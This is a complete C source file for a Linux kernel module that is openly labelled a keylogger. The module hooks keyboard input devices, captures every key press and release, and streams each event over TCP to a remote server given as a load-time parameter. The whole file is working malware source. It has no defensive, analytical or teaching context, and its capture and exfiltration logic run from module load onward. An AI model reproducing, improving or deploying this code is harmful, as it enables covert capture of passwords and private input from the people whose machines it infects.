#include <linux/module.h>
#include <linux/printk.h>
#include <linux/init.h>
#include <linux/input.h>
#include <linux/kernel.h>
#include <linux/net.h>
#include <linux/in.h>
#include <linux/socket.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/inet.h>

static char *address = "none";
static int port = 0;

module_param(address, charp, 0000);
MODULE_PARM_DESC(address, "The IP address of the server to connect to");
module_param(port, int, 0);
MODULE_PARM_DESC(port, "The port number of the server to connect to");

static struct socket *sock;

static int connect_to_server(void)
{
	struct sockaddr_in saddr;
	int ret;

	if (strcmp(address, "none") == 0)
	{
		pr_err("No server address provided\n");
		return -EINVAL;
	}

	ret = sock_create(AF_INET, SOCK_STREAM, IPPROTO_TCP, &sock);
	if (ret < 0)
	{
		pr_err("Failed to create socket: %d\n", ret);
		return ret;
	}

	memset(&saddr, 0, sizeof(saddr));
	saddr.sin_family = AF_INET;
	saddr.sin_port = htons(port);

	if (!in4_pton(address, -1, (u8 *)&saddr.sin_addr.s_addr, -1, NULL))
	{
		pr_err("Invalid IP address: %s\n", address);
		sock_release(sock);
		return -EINVAL;
	}

	ret = sock->ops->connect(sock, (struct sockaddr *)&saddr, sizeof(saddr), 0);
	if (ret < 0)
	{
		pr_err("Failed to connect to server: %d\n", ret);
		sock_release(sock);
		return ret;
	}

	pr_info("Connected to server at %s:%d\n", address, port);
	return 0;
}

static int send_message(const char *msg)
{
	struct msghdr msg_hdr;
	struct kvec iov;
	int ret;

	if (!sock)
	{
		pr_err("Socket is not initialized\n");
		return -ENOTCONN;
	}

	memset(&msg_hdr, 0, sizeof(msg_hdr));
	iov.iov_base = (char *)msg;
	iov.iov_len = strlen(msg);

	ret = kernel_sendmsg(sock, &msg_hdr, &iov, 1, iov.iov_len);
	if (ret < 0)
	{
		pr_err("Failed to send message: %d\n", ret);
		return ret;
	}

	return 0;
}

static void disconnect_server(void)
{
	if (sock)
	{
		sock_release(sock);
		sock = NULL;
		pr_info("Disconnected from server\n");
	}
}

static void kb_event(struct input_handle *handle, unsigned int type, unsigned int code, int value)
{
	if (type == EV_KEY)
	{
		char msg[64];
		snprintf(msg, sizeof(msg), "%u|%d\n", code, value);
		if (send_message(msg) < 0)
		{
			pr_err("Failed to send key event\n");
		}
		else
		{
			pr_info("Key event: code=%u, value=%d\n", code, value);
		}
	}
}

static int kb_connect(struct input_handler *handler, struct input_dev *dev, const struct input_device_id *id)
{
	struct input_handle *handle;
	int err;

	handle = kzalloc(sizeof(struct input_handle), GFP_KERNEL);
	if (!handle)
	{
		pr_err("Failed to allocate input handle\n");
		return -ENOMEM;
	}

	handle->dev = dev;
	handle->handler = handler;
	handle->name = "keylogger_handle";

	err = input_register_handle(handle);
	if (err)
	{
		pr_err("Failed to register input handle: %d\n", err);
		kfree(handle);
		return err;
	}

	err = input_open_device(handle);
	if (err)
	{
		pr_err("Failed to open input device: %d\n", err);
		input_unregister_handle(handle);
		kfree(handle);
		return err;
	}

	pr_info("Keyboard connected: %s\n", dev->name);
	return 0;
}

static void kb_disconnect(struct input_handle *handle)
{
	input_close_device(handle);
	input_unregister_handle(handle);
	kfree(handle);
	pr_info("Keyboard disconnected\n");
}

static const struct input_device_id kb_ids[] = {
	{
		.flags = INPUT_DEVICE_ID_MATCH_EVBIT | INPUT_DEVICE_ID_MATCH_KEYBIT,
		.evbit = { BIT_MASK(EV_KEY) | BIT_MASK(EV_LED) }, 
		.keybit = { [BIT_WORD(KEY_A)] = BIT_MASK(KEY_A) }, 
	},
	{},
};


static struct input_handler kb_handler = {
	.event = kb_event,
	.connect = kb_connect,
	.disconnect = kb_disconnect,
	.name = "keylogger_handler",
	.id_table = kb_ids,
};


static int __init keylogger_init(void)
{
	int ret;

	pr_info("Keylogger module loading\n");

	ret = connect_to_server();
	if (ret < 0)
	{
		pr_err("Failed to connect to server\n");
		return ret;
	}

	ret = input_register_handler(&kb_handler);
	if (ret < 0)
	{
		pr_err("Failed to register input handler: %d\n", ret);
		disconnect_server();
		return ret;
	}

	pr_info("Keylogger module loaded\n");
	return 0;
}

static void __exit keylogger_exit(void)
{
	input_unregister_handler(&kb_handler);
	disconnect_server();
	pr_info("Keylogger module unloaded\n");
}

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Your Name");
MODULE_DESCRIPTION("A simple keylogger kernel module");
MODULE_VERSION("1.0");

module_init(keylogger_init);
module_exit(keylogger_exit);
